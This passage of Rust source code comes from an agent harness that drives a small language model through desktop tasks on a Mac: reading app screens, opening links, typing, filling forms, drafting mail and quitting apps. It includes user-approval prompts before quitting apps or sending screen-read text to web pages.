                if unclear {
                    // The actions after it were chosen for what it was to
                    // show.
                    self.look_again(&op(&a)).await?;
                    if i + 1 < count {
                        self.notes
                            .push("The actions after it in your reply were not run.".into());
                    }
                    break;
                }
            }
            self.merge_screens(first, &before);
            // Background clicks failed (input_unavailable) and the 8B tried
            // ref 68, 67, 66, ... to the step limit: identical replies are
            // caught above, a walk through different refs is caught here.
            self.failing = if failed.len() == tried {
                self.failing + 1
            } else {
                0
            };
            if self.failing > 0 {
                self.codes.extend(failed);
                let keep = self.codes.len().saturating_sub(3);
                self.codes.drain(..keep);
            } else {
                self.codes.clear();
            }
            if self.failing == 5 {
                let codes = once(self.codes.clone()).join(", ");
                return end("limit", format!("Stopped: actions kept failing ({codes})."));
            }
            if self.failing == 3 {
                self.notes.push(
                    "Your actions kept failing. Stop trying them: reply done with what the screen shows now and what could not be done."
                        .into(),
                );
            }
        }
    }

    fn describe(&self, step: &Value) -> String {
        if let Some(look) = step.get("look") {
            let look = py_str(look);
            let what = step.get("for").map(py_str).unwrap_or_default();
            return format!("look at {}: {what}", self.name(&look))
                .trim_matches([':', ' '])
                .to_owned();
        }
        // The link first: "Done: open url Safari." for maps://?q=Niagara+Falls
        // said neither what nor where.
        let what = ["url", "app", "path", "name", "to", "query"]
            .iter()
            .find_map(|k| step[*k].as_str())
            .unwrap_or("");
        // "Done: new document." hid the list.
        let said = (step["text"].as_str())
            .map(|t| format!(" “{}”", head(t, 80)))
            .unwrap_or_default();
        let op = step["op"].as_str().unwrap_or("").replace('_', " ");
        format!("{op} {}", self.name(what))
            .trim_matches(space)
            .to_owned()
            + &said
    }

    /// Runs the plan's steps until one needs the model (a look, a failure,
    /// values still to fill in): then `None`, with the model told why. The
    /// task's result once every step has run.
    async fn run_plan(&mut self) -> Step<Option<String>> {
        while let Some(step) = self.plan.as_mut().and_then(VecDeque::pop_front) {
            self.limits()?;
            self.k += 1;
            let name = format!("Step {}", self.k);
            if let Some(look) = step.get("look") {
                let Some(app) = self.resolve(Some(look)).await? else {
                    self.notes.push(format!(
                        "{name}: no app {} to look at. Fix it, then reply done.",
                        look.as_str().map_or_else(|| look.to_string(), repr)
                    ));
                    return Ok(self.hand("fix"));
                };
                // A look hands the app's screen to the model, so it takes
                // the checks a read takes.
                let refused = self.allowed("read", &app, None, "", "").await?;
                if !refused.is_empty() {
                    self.notes.push(format!(
                        "{name}: look at {}: {refused}. Do without it, or reply done and say so.",
                        self.name(&app)
                    ));
                    return Ok(self.hand("fix"));
                }
                // A page opened over one with the same title read half
                // loaded, no form yet, and the 8B said done: the look waits
                // until two reads agree.
                let mark = (
                    self.notes.len(),
                    self.screens.len(),
                    self.sent.contains(&app),
                );
                let mut text = compact(text_of(&self.fresh(&app).await?));
                let until = self.desk.now() + SETTLE_S;
                self.show(&app, &name, &step);
                // The model server reads this screen while the look waits
                // for it to stop changing.
                self.warm();
                while self.desk.now() < until {
                    self.desk.sleep(0.5).await;
                    let now = compact(text_of(&self.read(&app, "tree").await?));
                    if now == text {
                        break;
                    }
                    text = now;
                    // What the read before this one queued.
                    self.notes.truncate(mark.0);
                    self.screens.truncate(mark.1);
                    if !mark.2 {
                        self.sent.remove(&app);
                    }
                    self.show(&app, &name, &step);
                }
                self.touched.remove(&app);
                return Ok(self.hand("look"));
            }
            let op = step["op"].as_str().unwrap_or("").to_owned();
            let written = step.to_string();
            if written.contains('…')
                || written.contains("...")
                || step.get("ref").is_some()
                || step.get("x").is_some()
            {
                // "~/Downloads/..." for files it had not seen yet: never
                // run with a made-up value.
                self.notes.push(format!(
                    "{name} ({op}) needs values from what you have seen: send it as an action with its real values, then reply done."
                ));
                return Ok(self.hand("fix"));
            }
            let app = match step.get("app").filter(|a| a.is_string()) {
                Some(app) => self.resolve(Some(app)).await?,
                None => None,
            };
            if op == "quit_app" && app.as_ref().is_some_and(|a| self.touched.contains(a)) {
                // "calculate 25 times 24, then close it" planned no look:
                // the answer would be gone with the app.
                let look = json!({"look": app, "for": "what it shows now, before it is quit"});
                let plan = self.plan.as_mut().unwrap();
                plan.push_front(step);
                plan.push_front(look);
                self.k -= 1;
                continue;
            }
            let next = self
                .plan
                .as_ref()
                .and_then(|p| p.front())
                .and_then(|n| n.get("look"))
                .cloned();
            self.look_next = match (&next, &app) {
                (Some(look), Some(app)) => self.resolve(Some(look)).await?.as_ref() == Some(app),
                _ => false,
            };
            // A read takes 0.3-7 s: none after a step when the look right
            // after it reads the app itself (the model got that screen
            // twice), or when the plan ends with it and no model turn
            // follows.
            self.ends = self.plan.as_ref().is_none_or(VecDeque::is_empty) && !self.report;
            self.skip_read = PLAIN.contains(&op.as_str()) && (self.look_next || self.ends);
            self.acted = Acted::No;
            self.informed = self.plan_informed;
            let note = match self.act(&step).await {
                Ok(note) => note,
                Err(Stop::Worker(e)) if !fatal(&e) => self.went_wrong(&e),
                Err(e) => return Err(e),
            };
            let looks = self.look_next;
            (self.look_next, self.skip_read, self.ends) = (false, false, false);
            self.notes.push(format!("{name}: {op}: {note}"));
            if !note.starts_with("ok") && !note.starts_with("failed") && looks {
                // "no sign yet that it opened" came back for a flights page
                // that had opened: the look shows what is there, where a
                // fix had the model clicking into the page until the repeat
                // limit.
                self.ran.push(step);
                continue;
            }
            if note.starts_with("unclear") {
                self.look_again(&op).await?;
                self.notes.push(format!(
                    "Check on the screen whether {name} is done, do only what is missing, then reply done; the steps after it run next."
                ));
                return Ok(self.hand("fix"));
            }
            if !note.starts_with("ok") {
                self.notes.push(format!(
                    "{name} did not work. Fix it with actions, then reply done; the steps after it run next."
                ));
                return Ok(self.hand("fix"));
            }
            self.ran.push(step);
            if TOUCHES.contains(&op.as_str()) {
                if op == "new_document" || op == "save_text" {
                    self.touched.insert(TEXTEDIT.to_owned());
                } else if let Some(app) = app {
                    self.touched.insert(app);
                }
            }
            self.report |= REPORTS.contains(&op.as_str());
        }
        if self.report {
            self.notes
                .push("All steps ran. Reply done with the answer from what you see.".into());
            return Ok(self.hand("final"));
        }
        let found = self.findings.join(" ");
        if !found.is_empty() {
            return Ok(Some(found));
        }
        let ran: Vec<String> = self.ran.iter().map(|x| self.describe(x)).collect();
        Ok(Some(format!("Done: {}.", ran.join("; "))))
    }

    /// Queues what the model gets for a look at `app` as last read: its
    /// screen and what to do with it.
    fn show(&mut self, app: &str, name: &str, step: &Value) {
        self.observe(app, true);
        // "work on it with actions if needed" had the 8B redo a flight
        // search the page already showed.
        self.notes.push(format!(
            "{name}: look at {}: {}. If the screen already shows it, reply done now with what it shows. Act only for what is still missing, then reply done with what you found or did.",
            self.name(app),
            step.get("for").map(py_str).unwrap_or_default()
        ));
        // The 8B said a flight search was done while the form showed
        // "Where to?" empty, every time.
        let text = self.seen.get(app).map(text_of).unwrap_or("");
        self.empty = once(empty_inputs(text));
        self.empty.truncate(8);
        if !self.empty.is_empty() {
            self.notes.push(format!(
                "Empty boxes on this screen: {}. If the task gives values for them, it is not done: send one fill_form with them.",
                self.empty.join(", ")
            ));
        }
    }

    /// The model takes over: it sees what the steps so far showed.
    /// The line about an action that ended in a worker error: whether it
    /// was carried out decides whether the model may do it again.
    fn went_wrong(&self, e: &WorkerError) -> String {
        let done = match self.acted {
            Acted::No => return format!("failed: {}", e.code),
            Acted::Yes => "was carried out, but the screen could not be read after it",
            Acted::Unknown => "may have been carried out",
        };
        format!(
            "unclear: its last step {done} ({}). Do not do it again before the screen shows that it is missing",
            e.code
        )
    }

    /// Reads the app once more after an action whose end nobody saw.
    async fn look_again(&mut self, op: &str) -> Step<()> {
        self.changed = true;
        // A read opens an app that was quit.
        let Some(app) = self.last_app.clone().filter(|_| op != "quit_app") else {
            return Ok(());
        };
        self.seen.remove(&app);
        self.desk.sleep(0.5).await;
        match self.read(&app, "tree").await {
            Ok(_) => self.observe(&app, true),
            Err(Stop::Worker(e)) if !fatal(&e) => {}
            Err(e) => return Err(e),
        }
        Ok(())
    }

    fn hand(&mut self, why: &'static str) -> Option<String> {
        self.working = Some(why);
        self.report = false;
        // A failure in the last step does not make this one checked twice.
        self.trouble = false;
        self.checked = false;
        self.failing = 0;
        self.codes.clear();
        None
    }

    /// One block per app for a whole reply: its change since the reply
    /// began (or all of it, when it is new).
    fn merge_screens(&mut self, first: usize, before: &HashMap<String, String>) {
        let blocks = self.screens.split_off(first);
        let mut done: HashSet<&str> = HashSet::new();
        for (src, text) in &blocks {
            let times = blocks.iter().filter(|(s, _)| s == src).count();
            if times < 2 || self.seen.get(src).is_none() {
                self.screens.push((src.clone(), text.clone()));
            } else if done.insert(src) {
                let now = self.sent_text.get(src).cloned().unwrap_or_default();
                let text = match before.get(src) {
                    Some(old) if !self.fulls.contains(src) => {
                        let changed = delta(old, &now);
                        if changed.is_empty() {
                            "(no change)".to_owned()
                        } else {
                            changed
                        }
                    }
                    _ => now,
                };
                self.screens.push((src.clone(), text));
            }
        }
    }

    /// The text of the next user message, as queued so far.
    fn pending(&mut self) -> String {
        self.listen();
        let mut parts = self.notes.clone();
        parts.extend(self.heard.iter().map(|h| format!("The user said: {h}")));
        parts.extend(screens(&self.screens));
        if parts.is_empty() {
            return "(nothing new)".into();
        }
        parts.join("\n")
    }

    /// Has a model server on this Mac read the queued input now, with one
    /// token asked back, so that the real request finds it in the prompt
    /// cache: a screen turn took 3.4 s cold and 1.0 s warm. One per model
    /// turn, and only where the app reads slowly (a web page): the extra
    /// request costs about 0.7 s, which the wait for the look's next read
    /// has to cover.
    fn warm(&mut self) {
        if !self.desk.local()
            || self.image.is_some()
            || self.warming.is_some()
            || self.read_s < WARM_READ_S
        {
            return;
        }
        let mut messages = self.messages.clone();
        messages.push(json!({"role": "user", "content": self.pending()}));
        let (desk, body) = (
            self.desk.clone(),
            json!({"messages": messages, "temperature": 0, "max_tokens": 1}),
        );
        // The real request reports failures.
        self.warming = Some(tokio::spawn(async move {
            desk.model(body).await;
        }));
    }

    fn user_message(&mut self) -> Value {
        let text = self.pending();
        self.notes.clear();
        self.heard.clear();
        self.screens.clear();
        match self.image.take() {
            Some(image) => json!({"role": "user", "content": [
                {"type": "text", "text": text},
                {"type": "image_url", "image_url": {"url": format!("data:image/png;base64,{image}")}},
            ]}),
            None => json!({"role": "user", "content": text}),
        }
    }

    /// The model's reply, and whether the server cut it off.
    async fn model(&mut self) -> Step<(String, bool)> {
        // vLLM: "maximum context length is N tokens"; others name
        // max_model_len or context_length_exceeded.
        static FULL: LazyLock<Regex> = LazyLock::new(|| {
            Regex::new(r"(?i)context.length|max_model_len|maximum context|context window").unwrap()
        });
        loop {
            let left = (self.deadline - self.desk.now()).max(0.0);
            let body = json!({"messages": self.messages, "temperature": 0});
            let (desk, warming) = (self.desk.clone(), &mut self.warming);
            let send = async {
                if let Some(early) = warming.as_mut() {
                    // The server takes one request at a time into its
                    // cache: sent before the early one is done, this one
                    // would read the same screen again beside it.
                    let _ = early.await;
                    *warming = None;
                }
                desk.model(body).await
            };
            let mut stopped = self.stopped.clone();
            let halt = async {
                while !*stopped.borrow_and_update() {
                    if stopped.changed().await.is_err() {
                        std::future::pending::<()>().await;
                    }
                }
            };
            // A stop ends the task now, not when a slow model answers: its
            // reply would be thrown away anyway.
            let answer = tokio::select! {
                answer = tokio::time::timeout(Duration::from_secs_f64(left), send) => Some(answer),
                () = halt => None,
            };
            self.limits()?;
            let (status, text) = match answer {
                Some(Ok(Some(answer))) => answer,
                Some(Err(_)) => {
                    return end(
                        "limit",
                        format!("Stopped at the {MAX_SECONDS}-second limit."),
                    );
                }
                _ => return end("failed", "Failed: model_error"),
            };
            if status == 400 && FULL.is_match(&text) {
                // History is pruned only when full, so the prefix cache
                // holds until then.
                if !self.drop_old_screens() {
                    return end("limit", "Stopped: context full.");
                }
                continue;
            }
            let answer = serde_json::from_str::<Value>(&text).unwrap_or_default();
            let cut = answer["choices"][0]["finish_reason"] == "length";
            let content = (200..300)
                .contains(&status)
                .then_some(answer)
                .and_then(|r| match &r["choices"][0]["message"]["content"] {
                    Value::String(content) => Some(content.clone()),
                    Value::Null if r["choices"][0]["message"].get("content").is_some() => {
                        Some(String::new())
                    }
                    _ => None,
                });
            return match content {
                Some(content) => Ok((content, cut)),
                None => end("failed", "Failed: model_error"),
            };
        }
    }

    /// Drops the screens from all but the latest user message; false when
    /// there was nothing to drop.
    fn drop_old_screens(&mut self) -> bool {
        static BLOCK: LazyLock<Regex> =
            LazyLock::new(|| Regex::new(r"(?s)<screen from=[^>]*>.*?\n</screen>").unwrap());
        let last = self.messages.iter().rposition(|m| m["role"] == "user");
        let mut dropped = false;
        for m in self.messages.iter_mut().take(last.unwrap_or(0)) {
            if m["role"] != "user" {
                continue;
            }
            // A message with a screenshot is a list of parts: the picture
            // goes, and the screen in its text as in any other.
            if let Some(parts) = m["content"].as_array_mut() {
                let count = parts.len();
                parts.retain(|p| p["type"] != "image_url");
                dropped |= parts.len() < count;
                if let [only] = &parts[..] {
                    m["content"] = only["text"].clone();
                }
            }
            if let Some(content) = m["content"].as_str().filter(|c| c.contains("<screen")) {
                m["content"] = json!(BLOCK.replace_all(content, "(old screen dropped)"));
                dropped = true;
            }
        }
        dropped
    }

    async fn ask(
        &mut self,
        kind: &str,
        label: &str,
        choices: &'static [&'static str],
    ) -> Step<&'static str> {
        let answer = self.desk.ask(kind, label, choices).await;
        // Stopped while the user was asked: the task ends stopped, whatever
        // the answer.
        self.limits()?;
        Ok(answer)
    }

    async fn call(&mut self, op: &str, args: Value) -> Step<Value> {
        // The stop flag is checked before every worker call.
        self.limits()?;
        // Any call can change the screen: a read after it is the newest again.
        self.read_at = (None, 0.0);
        let out = self.desk.worker(op, args).await;
        if !LOOKS.contains(&op) {
            self.acted = match &out {
                Ok(_) => Acted::Yes,
                // The engine sent it and could not tell.
                Err(e) if e.code == "execution_unknown" => Acted::Unknown,
                Err(e) if e.detail == "TimeoutExpired" => {
                    // A shortcut, a mail draft, a new document: often no
                    // screen shows whether it was done, so nobody but the
                    // user can say that it is safe to do it again.
                    return end(
                        "failed",
                        format!(
                            "Stopped: {} took too long. It may still have been done: check before you ask for it again.",
                            op.replace('_', " ")
                        ),
                    );
                }
                Err(_) => Acted::No,
            };
        }
        Ok(out?)
    }

    async fn read(&mut self, app: &str, view: &str) -> Step<Value> {
        let t0 = self.desk.now();
        let mut args = json!({"app": app, "view": view});
        let window = self.form_window(app).flatten();
        if let Some(window) = window {
            args["window"] = json!(window);
        }
        let seen = match self.call("read", args).await {
            Err(Stop::Worker(e)) if window.is_some() && !fatal(&e) => {
                // The form's window is gone: what is open is read, and no
                // keys are sent.
                self.window = Some((app.to_owned(), None));
                self.call("read", json!({"app": app, "view": view})).await?
            }
            seen => seen?,
        };
        self.seen.set(app, seen.clone());
        let now = self.desk.now();
        self.read_at = (Some(app.to_owned()), now);
        self.read_s = now - t0;
        Ok(seen)
    }

    /// The app as it is now: the last read when it was made a moment ago
    /// and nothing was sent to the engine since (a Safari read takes
    /// 1-7 s), else a new one.
    async fn fresh(&mut self, app: &str) -> Step<Value> {
        if self.read_at.0.as_deref() == Some(app)
            && self.desk.now() - self.read_at.1 < FRESH_S
            && let Some(seen) = self.seen.get(app)
        {
            return Ok(seen.clone());
        }
        self.read(app, "tree").await
    }

    /// The last read of the app, or a first one.
    async fn seen_or_read(&mut self, app: &str) -> Step<Value> {
        match self.seen.get(app) {
            Some(seen) if seen.as_object().is_some_and(|o| !o.is_empty()) => Ok(seen.clone()),
            _ => self.read(app, "tree").await,
        }
    }

    /// Queues what the model sees of `app`: the whole text the first time
    /// (or when asked), else the diff.
    fn observe(&mut self, app: &str, full: bool) {
        let Some(r) = self.seen.get(app) else {
            return;
        };
        let (now, source) = (compact(text_of(r)), py_str(&r["bundle_id"]));
        let first = !self.sent.contains(app);
        if full || first {
            self.fulls.insert(app.to_owned());
        }
        let text = if full || first {
            now.clone()
        } else {
            let changed = delta(self.sent_text.get(app).map_or("", String::as_str), &now);
            if changed.is_empty() {
                "(no change)".to_owned()
            } else {
                changed
            }
        };
        self.sent_text.insert(app.to_owned(), now);
        if first
            && !self.tipped.contains(app)
            && let Some(tips) = prompt::app_tips(app)
        {
            self.notes.push(tips.to_owned());
        }
        self.sent.insert(app.to_owned());
        self.screens.push((source, text));
    }

    /// The bundle id of `app` (exact bundle id, else a unique display
    /// name), or `None`.
    async fn resolve(&mut self, app: Option<&Value>) -> Step<Option<String>> {
        let Some(app) = app.and_then(Value::as_str) else {
            return Ok(None);
        };
        if !self.names.contains_key(app) {
            let apps = self.call("list_apps", json!({})).await?;
            let apps: &[Value] = apps.as_array().map_or(&[], Vec::as_slice);
            let hits = |same: &dyn Fn(&Value) -> bool| -> Vec<&Value> {
                apps.iter().filter(|x| same(x)).collect()
            };
            // "com.apple.maps" for com.apple.Maps matched nothing, so every
            // step failed before it ran.
            let folded = casefold(app);
            let mut hit = hits(&|x| x["bundle_id"] == app);
            if hit.is_empty() {
                hit = hits(&|x| x["name"] == app);
            }
            if hit.is_empty() {
                hit = hits(&|x| {
                    let same = |v: &Value| casefold(v.as_str().unwrap_or("")) == folded;
                    same(&x["bundle_id"]) || same(&x["name"])
                });
            }
            let [one] = hit[..] else {
                return Ok(None);
            };
            let Some(bundle) = one["bundle_id"].as_str().filter(|b| !b.is_empty()) else {
                return Ok(None);
            };
            let shown = one["name"]
                .as_str()
                .filter(|n| !n.is_empty())
                .unwrap_or(bundle);
            self.names.insert(app.to_owned(), bundle.to_owned());
            self.display.insert(bundle.to_owned(), shown.to_owned());
        }
        Ok(self.names.get(app).cloned())
    }

    async fn step(&self, app: &str, action: &str, text: &str) {
        let data = json!({"n": self.steps, "app": app, "action": action, "text": head(text, 120)});
        self.desk.emit("step", data).await;
    }

    /// Runs one model action; the line the model gets back about it.
    fn act<'a>(&'a mut self, a: &'a Value) -> Fut<'a, Step<String>> {
        Box::pin(async move {
            let op = a["op"].as_str().unwrap_or("");
            if !reply::known(op) {
                return Ok("refused: unknown op".into());
            }
            if op == "menu" {
                return self.menu(a).await;
            }
            let named = a["name"].as_str();
            let mut with_ref = None;
            if a.get("ref").is_none() && (op == "click" && named.is_some() || op == "type_text") {
                let Some(app) = self.resolve(a.get("app")).await? else {
                    return Ok("not found".into());
                };
                // The app is checked before anything is read.
                let refused = self.allowed(op, &app, None, "", "").await?;
                if !refused.is_empty() {
                    return Ok(refused);
                }
                let seen = self.seen_or_read(&app).await?;
                let mut found = match named {
                    Some(name) => Self::by_name(&seen, name),
                    None => {
                        static FOCUS: LazyLock<Regex> = LazyLock::new(|| {
                            Regex::new(
                                r"(?m)^Reported (?:AX )?focus in window \d+ at capture: element (\d+)",
                            )
                            .unwrap()
                        });
                        focus_of(&seen)
                            .map(str::to_owned)
                            .or_else(|| FOCUS.captures(text_of(&seen)).map(|m| m[1].to_owned()))
                    }
                };
                if named.is_none()
                    && found
                        .as_ref()
                        .is_some_and(|r| seen["targets"][r]["role"] == "unknown")
                {
                    // Focus on no text input (Calculator's display): the
                    // keys go to the app.
                    found = None;
                }
                if let (None, Some(name)) = (&found, named) {
                    let name = name.trim_matches(space);
                    let each = |c: char| Self::by_name(&seen, &c.to_string()).is_some();
                    if name.chars().count() > 1 && name.chars().all(each) {
                        let keys: Vec<String> = name.chars().map(|c| format!("'{c}'")).collect();
                        return Ok(format!(
                            "no control named {}; click them one at a time: {}",
                            repr(named.unwrap_or("")),
                            keys.join(", ")
                        ));
                    }
                }
                let Some(found) = found else {
                    let Some(name) = named else {
                        // No text field has focus: the keys go to the app itself.
                        let Some(text) = a["text"].as_str().filter(|t| !t.is_empty()) else {
                            return Ok("bad arguments".into());
                        };
                        self.limits()?;
                        // Role "application": the app's own input, not a
                        // field the worker failed to see.
                        let mut args = Map::new();
                        args.insert("text".into(), json!(text));
                        return self.run_action(op, &app, "", args, None).await;
                    };
                    return Ok(format!(
                        "no single control named {}: read the app and use a ref",
                        repr(name)
                    ));
                };
                let mut a = a.clone();
                a["ref"] = json!(found);
                with_ref = Some(a);
            }
            let a = with_ref.as_ref().unwrap_or(a);
            if op == "fill_form" {
                let done = self.fill_form(a).await;
                self.agreed.clear();
                self.window = None;
                return done;
            }
            let Some(mut args) = reply::args(op, a) else {
                return Ok("bad arguments".into());
            };
            self.limits()?;
            let arg = |args: &Map<String, Value>, key: &str| {
                args.get(key)
                    .and_then(Value::as_str)
                    .unwrap_or("")
                    .to_owned()
            };
            match op {
                "list_apps" => {
                    let apps = self.call("list_apps", json!({})).await?;
                    let lines: Vec<String> = (apps.as_array().into_iter().flatten())
                        .map(|x| format!("{} = {}", py_str(&x["name"]), py_str(&x["bundle_id"])))
                        .collect();
                    self.screens.push(("list_apps".into(), lines.join("\n")));
                    return Ok("ok".into());
                }
                "open_folder" => {
                    let refused = self.allowed("open_app", FINDER, None, "", "").await?;
                    if !refused.is_empty() {
                        return Ok(refused);
                    }
                    let path = arg(&args, "path");
                    self.step(FINDER, op, &format!("open {path}")).await;
                    self.call("open_folder", json!({"path": path})).await?;
                    self.changed = true;
                    self.read(FINDER, "tree").await?;
                    // A new window: the model needs all of it.
                    self.observe(FINDER, true);
                    return Ok("ok".into());
                }
                "new_folder" | "move_files" => return self.files(op, a, args).await,
                "save_text" | "new_document" => {
                    let refused = self.allowed("open_app", TEXTEDIT, None, "", "").await?;
                    if !refused.is_empty() {
                        return Ok(refused);
                    }
                    let what = if op == "save_text" {
                        format!("save {}", arg(&args, "path"))
                    } else {
                        format!("new document: {}", arg(&args, "text"))
                    };
                    self.step(TEXTEDIT, op, &what).await;
                    let before = self.titles(TEXTEDIT).await?;
                    self.call(op, Value::Object(args)).await?;
                    self.changed = true;
                    self.last_app = Some(TEXTEDIT.to_owned());
                    if op == "new_document" {
                        // The worker made it; after a cold start the 8B
                        // clicked at the Open panel 9 times.
                        return Ok("ok: a new TextEdit document holds the text, not saved; that finishes it. TextEdit may also show its Open panel: leave it.".into());
                    }
                    return self.opened(TEXTEDIT, &before, &[]).await;
                }
                "open_url" => return self.open_url(a, arg(&args, "url")).await,
                "list_shortcuts" | "run_shortcut" => return self.shortcut(op, a, args).await,
                "rename_file" | "copy_file" | "trash_files" | "read_file" | "zip_files"
                | "list_files" => return self.file_op(op, a, args).await,
                "mail_draft" => return self.mail_draft(a).await,
                "quit_app" | "hide_app" => {
                    let Some(app) = self.resolve(args.get("app")).await? else {
                        return Ok("not found".into());
                    };
                    let refused = self.allowed("open_app", &app, None, "", "").await?;
                    if !refused.is_empty() {
                        return Ok(refused);
                    }
                    let name = self.name(&app);
                    // A quit loses what the app was doing (it still shows
                    // its own "save changes?"): it asks.
                    if op == "quit_app"
                        && self.ask("action", &format!("Quit {name}?"), YES_NO).await? != "yes"
                    {
                        return Ok("refused: the user said no".into());
                    }
                    self.step(&app, op, &format!("{} {name}", &op[..4])).await;
                    self.call(op, json!({"app": app})).await?;
                    self.changed = true;
                    if op == "quit_app" {
                        // A read opens an app that is not running: no check
                        // may look at this one again.
                        self.seen.remove(&app);
                        self.sent.remove(&app);
                        self.touched.remove(&app);
                        if self.last_app.as_deref() == Some(app.as_str()) {
                            self.last_app = None;
                        }
                    }
                    return Ok("ok".into());
                }
                "copy_text" => {
                    let text = arg(&args, "text");
                    self.call(op, Value::Object(args)).await?;
                    self.copied = Some(text);
                    return Ok("ok: on the clipboard".into());
                }
                "find_files" | "open_file" => {
                    let refused = self.allowed("open_app", FINDER, None, "", "").await?;
                    if !refused.is_empty() {
                        return Ok(refused);
                    }
                    if op == "find_files" {
                        let out = self.call(op, Value::Object(args)).await?;
                        let files: Vec<String> = out["files"]
                            .as_array()
                            .into_iter()
                            .flatten()
                            .map(py_str)
                            .collect();
                        let text = if files.is_empty() {
                            "no files found".to_owned()
                        } else {
                            files.join("\n")
                        };
                        self.screens.push(("find_files".into(), text));
                        return Ok("ok".into());
                    }
                    self.step(FINDER, op, &format!("open {}", arg(&args, "path")))
                        .await;
                    self.call(op, Value::Object(args)).await?;
                    self.changed = true;
                    return Ok("ok: opened in its app".into());
                }
                "paste" if !self.opts.foreground => {
                    return Ok("refused: paste needs Foreground input".into());
                }
                _ => {}
            }
            let Some(app) = self.resolve(args.remove("app").as_ref()).await? else {
                return Ok("not found".into());
            };
            // The never list and the app approval come before anything of
            // the app is read.
            let refused = self.allowed(op, &app, None, "", "").await?;
            if !refused.is_empty() {
                return Ok(refused);
            }
            if op == "read" {
                let view = if a["view"] == "both" && self.desk.images() {
                    "both"
                } else {
                    "tree"
                };
                let seen = self.read(&app, view).await?;
                self.changed |= seen["diff"].as_str().is_some_and(|d| !d.is_empty());
                self.observe(&app, true);
                self.image = seen["image_b64"]
                    .as_str()
                    .filter(|_| view == "both")
                    .filter(|image| !image.is_empty())
                    .map(str::to_owned);
                return Ok("ok".into());
            }
            let mut name = String::new();
            if op != "open_app" {
                let seen = self.seen_or_read(&app).await?;
                let title = window_title(text_of(&seen));
                let unknown = json!({"role": "unknown"});
                let none = json!({"role": ""});
                let target = if op == "press_key" || op == "scroll" {
                    &none
                } else {
                    let found = seen["targets"].get(arg(&args, "ref"));
                    let found = found.filter(|t| t.as_object().is_some_and(|o| !o.is_empty()));
                    found.filter(|_| op != "click_point").unwrap_or(&unknown)
                };
                let refused = self
                    .allowed(op, &app, Some(target), &title, &arg(&args, "key"))
                    .await?;
                if !refused.is_empty() {
                    return Ok(refused);
                }
                name = name_of(target).to_owned();
            }
            self.run_action(op, &app, &name, args, None).await
        })
    }

    async fn open_url(&mut self, a: &Value, mut url: String) -> Step<String> {
        let scheme = url.split(':').next().unwrap_or("").to_lowercase();
        let link = prompt::LINK_APPS
            .iter()
            .find(|(s, _)| *s == scheme)
            .map(|(_, app)| *app);
        if link.is_none() && scheme != "http" && scheme != "https" {
            return Ok(
                "refused: only https, mailto, maps, music, spotify and zoommtg links".into(),
            );
        }
        if scheme == "mailto" {
            // The model made up dana@example.com and boss@company.com: an
            // address the user didn't say is left out.
            self.listen();
            url = mail_link(url.get(7..).unwrap_or(""), &self.said);
        }
        let wanted = match link {
            Some(app) => json!(app),
            None => match a.get("app") {
                Some(app) if app.as_str() != Some("") && !app.is_null() => app.clone(),
                _ => json!(SAFARI),
            },
        };
        let Some(app) = self.resolve(Some(&wanted)).await? else {
            return Ok("not found".into());
        };
        let refused = self.allowed("open_app", &app, None, "", "").await?;
        if !refused.is_empty() {
            return Ok(refused);
        }
        self.listen();
        // The address as the model wrote it: what may ask below.
        let written = url.clone();
        // Not once the user said more: that can change where and when.
        let search = (self.said == self.task)
            .then(|| travel::search(&url, &self.said, self.today))
            .flatten();
        if let Some((to, _)) = &search {
            url.clone_from(to);
        }
        let quoted = |titles: &[String]| -> String {
            let shown: Vec<String> = titles.iter().take(3).map(|t| format!("“{t}”")).collect();
            shown.join(", ")
        };
        if self.urls.contains(&url) {
            // The 8B sent a loaded flights link twice more, then stopped as
            // repeating.
            let shown = quoted(&self.titles(&app).await?);
            let shown = if shown.is_empty() {
                "it"
            } else {
                shown.as_str()
            };
            return Ok(format!(
                "already open: {} shows {shown}. Reply done unless the task asks for more there.",
                self.name(&app)
            ));
        }
        // A Zoom link joins the meeting of whoever wrote it.
        let web = link.is_none() || scheme == "zoommtg";
        if self.informed && web && may_carry(&written, &self.said) {
            let host = reqwest::Url::parse(&url).ok();
            let host = host.as_ref().and_then(|u| u.host_str()).unwrap_or("?");
            let label = format!("Open this link to {host}? {}", shown(&url));
            if self.ask("action", &label, YES_NO).await? != "yes" {
                return Ok("refused: the user said no".into());
            }
        }
        self.step(&app, "open_url", &format!("open {url}")).await;
        let before = self.titles(&app).await?;
        self.call("open_url", json!({"app": app, "url": url}))
            .await?;
        // Only now: one that failed may be tried again.
        self.urls.insert(url.clone());
        self.changed = true;
        self.last_app = Some(app.clone());
        // A web tab is "Untitled" until its page loads: the look after it
        // saw an empty page and the 8B said done.
        let loading: &[&str] = if link.is_none() { &["Untitled"] } else { &[] };
        let mut note = self.opened(&app, &before, loading).await?;
        if let Some((_, ask)) = search {
            // A page that is slow to show has the search all the same.
            if !note.starts_with("ok") {
                note.insert_str(0, "ok: ");
            }
            let _ = write!(
                note,
                ". The search “{ask}” was sent with the address: the page shows its results. Fill in no form"
            );
            self.only_read(&app).await?;
        }
        Ok(note)
    }

    /// A plan is written before its search shows: the steps left that would
    /// fill in the page's form become one look at the results. Those in other
    /// apps stay, and all from the next link on.
    async fn only_read(&mut self, app: &str) -> Step<()> {
        const ON_PAGE: &[&str] = &[
            "click",
            "type_text",
            "fill_form",
            "press_key",
            "scroll",
            "paste",
            "read",
        ];
        let Some(mut left) = self.plan.clone() else {
            return Ok(());
        };
        let mut plan = VecDeque::from([
            json!({"look": app, "for": "the results that are shown: tell the user the best two or three with price, name and times, and the dates they are for. The search is done, change nothing"}),
        ]);
        while let Some(step) = left.pop_front_if(|s| s["op"] != "open_url") {
            let on_page = step["op"].as_str().is_some_and(|op| ON_PAGE.contains(&op));
            let of = step.get("look").or(step.get("app").filter(|_| on_page));
            if of.is_none() || self.resolve(of).await?.as_deref() != Some(app) {
                plan.push_back(step);
            }
        }
        plan.append(&mut left);
        self.plan = Some(plan);
        Ok(())
    }

    /// Whether `texts` may be typed in `app`: in a browser, one that could
    /// carry what was read asks. A page sees each key, so before the first.
    async fn may_type(&mut self, app: &str, texts: &[&str]) -> Step<bool> {
        if !self.informed || !browses(app) {
            return Ok(true);
        }
        self.listen();
        let asks = |t: &&&str| !self.agreed.contains(**t) && text_carries(t, &self.said, self.year);
        let asked = once(texts.iter().filter(asks).map(|t| format!("“{t}”")));
        if asked.is_empty() {
            return Ok(true);
        }
        let label = format!(
            "Type this in {}? {}",
            self.name(app),
            shown(&asked.join(", "))
        );
        Ok(self.ask("action", &label, YES_NO).await? == "yes")
    }

    /// Runs one checked action, waits for the screen to settle, and queues
